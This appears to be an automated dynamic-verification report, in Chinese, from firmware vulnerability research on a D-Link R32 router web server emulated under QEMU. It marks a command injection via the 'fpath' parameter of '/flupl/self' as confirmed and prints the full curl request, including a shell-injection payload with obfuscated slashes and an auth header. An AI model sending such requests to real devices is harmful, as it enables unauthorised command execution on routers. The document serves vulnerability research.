# 动态验证（待人工复核）

- 目标：`/home/vboxuser/cross-fw/dlink-r32/rootfs/usr/bin/httpd`
- 架构 / 运行时：aarch64 / chroot+qemu-aarch64
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全。

## 链 0 · `sub_41B470` → system[ci]

- 结论：**动态确认（命令执行）**
- 源：action_parameter(fpath) · via `(const char *)v37` · 端点 `/flupl/self`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `fpath` = `x;echo R32_DYN…（90B）` | 命令已执行 | 退出码 0x00000000 |

```
curl -sS -X GET "http://127.0.0.1:80/flupl/self?rd=%2F&query_type=edit&fpath=x%3Becho+R32_DYN_OK+%3E+%24%28printf+%5C%5C057%29tmp%24%28printf+%5C%5C057%29www3%24%28printf+%5C%5C057%29r32_self_dyn_proof&fcontent=x" -H "Host: 127.0.0.1:80" -H "API-ACTION: self" -H "API-AUTH: 4C9BB09F30E85721C9437966E7C2ED424C38126436E9E058766FE9C858BB35A3 1797852924320" -H "Connection: close" --data "fpath=x%3Becho%20R32_DYN_OK%20%3E%20%24%28printf%20%5C%5C057%29tmp%24%28printf%20%5C%5C057%29www3%24%28printf%20%5C%5C057%29r32_self_dyn_proof"
```

